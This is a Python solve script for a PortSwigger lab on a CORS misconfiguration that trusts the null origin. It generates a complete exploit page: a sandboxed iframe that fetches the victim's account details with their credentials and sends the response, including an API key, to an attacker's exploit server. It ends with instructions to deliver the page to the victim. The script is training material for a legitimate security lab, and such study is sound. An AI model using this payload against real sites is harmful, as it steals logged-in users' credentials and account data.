#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: CORS vulnerability with trusted null origin.

Generates the exploit HTML. A sandboxed iframe with a data: URL sends
requests with Origin: null, which the server whitelists.
"""

import argparse


EXPLOIT_TEMPLATE = """\
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = function() {{
      location = 'https://{exploit_host}/log?key=' + encodeURIComponent(this.responseText);
    }};
    req.open('GET', 'https://{lab_host}/accountDetails', true);
    req.withCredentials = true;
    req.send();
  <\/script>">
</iframe>
"""


def main():
    parser = argparse.ArgumentParser(
        description="Generate CORS trusted null origin exploit"
    )
    parser.add_argument("lab_host", help="Lab hostname")
    parser.add_argument("exploit_host", help="Exploit server hostname")
    args = parser.parse_args()

    print(EXPLOIT_TEMPLATE.format(
        lab_host=args.lab_host,
        exploit_host=args.exploit_host,
    ))
    print("# Host the above on your exploit server body, then deliver to victim.")
    print("# Check /log on the exploit server for the API key.")


if __name__ == "__main__":
    main()
